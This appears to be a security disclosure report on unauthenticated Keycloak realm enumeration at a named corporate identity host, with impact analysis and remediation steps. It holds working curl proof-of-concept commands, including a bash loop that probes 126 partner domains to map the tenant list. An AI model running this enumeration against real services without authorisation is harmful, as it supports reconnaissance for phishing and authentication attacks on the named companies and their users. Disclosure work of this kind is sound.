# Report 62: Unauthenticated Keycloak Realm Enumeration Discloses 127+ White-Label Partner Domains

**Target:** `id.corporatetools.com` (also `id.northwestregisteredagent.com`)  
**Date:** 2026-12-09  
**Severity:** Medium (CVSS 5.3)  
**Type:** Information Disclosure / Business Logic  

## CVSS v3.1 Score: 5.3 Medium

```
AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N
```

## Summary

The Keycloak (KC) multi-realm identity platform at `id.corporatetools.com` exposes a public unauthenticated endpoint at `/auth/realms/{realm-name}` for each tenant realm. All 127+ white-label partner realms are publicly enumerable without any authentication, allowing an unauthenticated attacker to:

1. Confirm whether any given domain name is a Corporate Tools white-label customer
2. Enumerate the complete list of CT's white-label brand portfolio
3. Obtain each realm's RSA public key and token-service URLs
4. Map the full corporate identity infrastructure

This is independently exploitable even without knowledge of the `TRUSTED_ISSUER_DOMAINS` list previously disclosed via `builder.corporatetools.com` (reported in Report 59).

## Technical Details

Keycloak's public realm metadata endpoint returns a JSON object with no authentication required:

```
GET https://id.corporatetools.com/auth/realms/{realm-name}
```

**Confirmed accessible realms (sample):**

| Realm | Token Service |
|-------|--------------|
| `northwestregisteredagent.com` | `https://id.corporatetools.com/auth/realms/northwestregisteredagent.com/protocol/openid-connect` |
| `nwra` | `https://id.corporatetools.com/auth/realms/nwra/protocol/openid-connect` |
| `corptools` | `https://id.corporatetools.com/auth/realms/corptools/protocol/openid-connect` |
| `formed.com` | `https://id.corporatetools.com/auth/realms/formed.com/protocol/openid-connect` |
| `incorporate.me` | `https://id.corporatetools.com/auth/realms/incorporate.me/protocol/openid-connect` |
| (122+ more) | ... |

**Sample response for `northwestregisteredagent.com` realm:**
```json
{
  "realm": "northwestregisteredagent.com",
  "public_key": "MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ...",
  "token-service": "https://id.corporatetools.com/auth/realms/northwestregisteredagent.com/protocol/openid-connect",
  "account-service": "https://id.corporatetools.com/auth/realms/northwestregisteredagent.com/account",
  "tokens-not-before": 0
}
```

**Enumeration methodology:**

The 126 domains from the `TRUSTED_ISSUER_DOMAINS` list (disclosed in Report 59) were all confirmed to have active KC realms. Additionally, the following realms were discovered via direct probing:
- `nwra` (shorthand realm, not in the domains list)
- `corptools` (CT's own platform realm)
- `northwestregisteredagent.com` (NWRA primary realm)

**Total confirmed: 129 realms**

**Proof of Concept:**
```bash
# Confirm realm existence (200 = exists, 404 = does not exist)
curl https://id.corporatetools.com/auth/realms/formed.com

# Output:
# {"realm":"formed.com","public_key":"MIIBIjANBgkqhkiG9w0B...","token-service":"https://id.corporatetools.com/auth/realms/formed.com/protocol/openid-connect",...}

# Enumerate all 126 known domains
while IFS= read -r domain; do
  status=$(curl -s -o /dev/null -w "%{http_code}" "https://id.corporatetools.com/auth/realms/$domain")
  echo "$status $domain"
done < trusted_issuer_domains.txt
```

## Impact

1. **Brand Portfolio Disclosure**: An attacker can enumerate all 127+ companies that use Corporate Tools' white-label platform, including their domain names and authentication configuration.

2. **Competitive Intelligence**: Competitors can determine which businesses use CT's platform, enabling targeted competitive sales campaigns against CT's customer base.

3. **Targeted Phishing**: The realm list reveals authentication endpoints for each brand, enabling targeted KC-spoofing phishing attacks against end-users of each white-label brand.

4. **Reconnaissance for Auth Attacks**: Each realm's public key and configuration is exposed, providing a roadmap for targeted attacks against individual realms (e.g., testing for misconfigured clients, weak password policies per-realm).

5. **Corroborates Report 59**: The `TRUSTED_ISSUER_DOMAINS` list from `builder.corporatetools.com` is independently confirmable via this KC realm enumeration, validating the env-config disclosure independently.

## Relationship to Report 59

Report 59 documented that `builder.corporatetools.com/env-config.js` discloses the `TRUSTED_ISSUER_DOMAINS` list in plaintext JavaScript. This report demonstrates that the same information is independently discoverable via KC realm enumeration — meaning that even if the env-config disclosure were fixed, the full partner portfolio could still be enumerated from the KC API.

## Remediation

1. **Restrict realm discovery endpoint**: Configure Keycloak to return 404 (instead of realm metadata) for unauthenticated requests to `/auth/realms/{realm}` for non-public-discovery contexts.

2. **KC Hostname SPI restriction**: Implement KC Hostname Provider to limit which realm names are served from which domains (each brand's realm should only be accessible from its own KC instance, not from the shared `id.corporatetools.com` host).

3. **Rate limiting on realm probe**: Apply aggressive rate limiting on the realm metadata endpoint to prevent bulk enumeration even if individual realms remain discoverable.

**Note:** Standard Keycloak configuration exposes the realm metadata endpoint by default. This requires a deliberate configuration change to restrict, but the risk is real and proportionate to the sensitivity of CT's customer portfolio.

## Curl Proof

```bash
# Realm exists (200):
curl -si https://id.corporatetools.com/auth/realms/formed.com
# HTTP/2 200
# {"realm":"formed.com","public_key":"MIIBIjANBgkqhkiG9w0B...","token-service":"..."}

# Realm exists (200):
curl -si https://id.corporatetools.com/auth/realms/northwestregisteredagent.com
# HTTP/2 200
# {"realm":"northwestregisteredagent.com","public_key":"MIIBIjANBgkqhkiG9w0B..."}

# Realm does not exist (404):
curl -si https://id.corporatetools.com/auth/realms/nonexistent-domain-xyz.com
# HTTP/2 404
```
